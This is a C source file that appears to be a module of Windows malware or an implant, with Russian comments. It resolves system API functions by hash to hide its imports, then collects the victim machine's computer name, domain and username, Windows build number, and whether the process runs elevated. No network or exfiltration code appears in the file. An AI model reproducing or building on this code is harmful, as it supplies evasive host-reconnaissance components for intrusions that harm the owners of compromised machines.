#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include "GetTargetInfo.h"
#include "api_resolver/resolver.h"
#include "crt/Mystring.h"

typedef NTSTATUS (WINAPI* pRtlGetVersion)(PRTL_OSVERSIONINFOW);

static MyWString WStrToMyWStr(const wchar_t* wstr) {
    MyWString res;
    if (!wstr) return res;
    res = wstr;
    return res;
}

static MyWString ConcatW(const wchar_t* a, const wchar_t* sep, const wchar_t* b) {
    MyWString res;
    if (a && *a) res = a;
    if (sep && *sep) {
        if (!res.empty()) res.append(sep);
        else               res = sep;
    }
    if (b && *b) {
        if (!res.empty()) res.append(b);
        else               res = b;
    }
    return res;
}

TargetInfo GetWinVersion() {
    TargetInfo Tinfo = { 0 };
    PVOID ntdll = GetModuleBaseByHash(H_NTDLL_DLL, false);
    if (!ntdll) return Tinfo;

    pRtlGetVersion MyRtlGetVersion = (pRtlGetVersion)GetExportByHash(ntdll, H_RTLGETVERSION);
    if (!MyRtlGetVersion) return Tinfo;

    RTL_OSVERSIONINFOW versionInfo = { 0 };
    versionInfo.dwOSVersionInfoSize = sizeof(RTL_OSVERSIONINFOW);

    if (MyRtlGetVersion(&versionInfo) != 0) return Tinfo;

    char verStr[64] = { 0 };
    sprintf(verStr, "%lu.%lu.%lu",
        versionInfo.dwMajorVersion,
        versionInfo.dwMinorVersion,
        versionInfo.dwBuildNumber);

    Tinfo.WindowsVersion = MyString(verStr);
    return Tinfo;
}

TargetInfo GetTargetInfo() {
    TargetInfo info = { 0 };
    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    PVOID advapi = GetModuleBaseByHash(H_ADVAPI32_DLL, false);

    WCHAR userNameBuf[256] = { 0 };
    WCHAR domainBuf[256]   = { 0 };

    if (k32) {
        // ===== ComputerName =====
        typedef BOOL (WINAPI* pGetComputerNameW)(LPWSTR, LPDWORD);
        pGetComputerNameW MyGetComputerNameW = (pGetComputerNameW)GetExportByHash(k32, H_GETCOMPUTERNAMEW);
        if (MyGetComputerNameW) {
            WCHAR buf[256] = { 0 };
            DWORD size = 256;
            if (MyGetComputerNameW(buf, &size)) {
                info.ComputerName = WStrToMyWStr(buf);
            }
        }

        // ===== UserName (резолв по хэшу) =====
        typedef BOOL (WINAPI* pGetUserNameW)(LPWSTR, LPDWORD);
        pGetUserNameW MyGetUserNameW = (pGetUserNameW)GetExportByHash(k32, H_GETUSERNAMEW);
        if (MyGetUserNameW) {
            DWORD size = 256;
            MyGetUserNameW(userNameBuf, &size);
        }
    }

    // ===== UserName fallback =====
    if (userNameBuf[0] == 0) {
        DWORD un = GetEnvironmentVariableW(L"USERNAME", userNameBuf, 256);
        if (un == 0 || un >= 256) userNameBuf[0] = 0;
    }

    // ===== Domain fallback =====
    if (domainBuf[0] == 0) {
        DWORD dn = GetEnvironmentVariableW(L"USERDOMAIN", domainBuf, 256);
        if (dn == 0 || dn >= 256) domainBuf[0] = 0;
    }

    // ===== Если домена нет — берём COMPUTERNAME (локальная учётка) =====
    if (domainBuf[0] == 0 && !info.ComputerName.empty()) {
        // ComputerName уже MyWString, скопируем в domainBuf
        const wchar_t* cn = info.ComputerName.c_str();
        if (cn) {
            DWORD i = 0;
            while (cn[i] && i < 255) { domainBuf[i] = cn[i]; i++; }
            domainBuf[i] = 0;
        }
    }

    // ===== Склейка DOMAIN\Username =====
    if (userNameBuf[0] != 0) {
        if (domainBuf[0] != 0) {
            info.Username = ConcatW(domainBuf, L"\\", userNameBuf);
        } else {
            info.Username = WStrToMyWStr(userNameBuf);
        }
    }

    TargetInfo verInfo = GetWinVersion();
    info.WindowsVersion = verInfo.WindowsVersion;

    if (advapi && k32) {
        typedef HANDLE (WINAPI* pGetCurrentProcess)();
        typedef BOOL (WINAPI* pOpenProcessToken)(HANDLE, DWORD, PHANDLE);
        typedef BOOL (WINAPI* pGetTokenInformation)(HANDLE, int, LPVOID, DWORD, LPDWORD);
        typedef BOOL (WINAPI* pCloseHandle)(HANDLE);

        pGetCurrentProcess MyGetCurrentProcess = (pGetCurrentProcess)GetExportByHash(k32, H_GETCURRENTPROCESS);
        pOpenProcessToken MyOpenProcessToken = (pOpenProcessToken)GetExportByHash(advapi, H_OPENPROCESSTOKEN);
        pGetTokenInformation MyGetTokenInformation = (pGetTokenInformation)GetExportByHash(advapi, H_GETTOKENINFORMATION);
        pCloseHandle MyCloseHandle = (pCloseHandle)GetExportByHash(k32, H_CLOSEHANDLE);

        if (MyGetCurrentProcess && MyOpenProcessToken && MyGetTokenInformation && MyCloseHandle) {
            HANDLE hToken = nullptr;
            if (MyOpenProcessToken(MyGetCurrentProcess(), 0x0008, &hToken)) {
                DWORD elevation = 0;
                DWORD returnedLen = 0;
                if (MyGetTokenInformation(hToken, 20, &elevation, sizeof(elevation), &returnedLen)) {
                    info.IsAdministrator = (elevation != 0);
                }
                MyCloseHandle(hToken);
            }
        }
    }

    return info;
}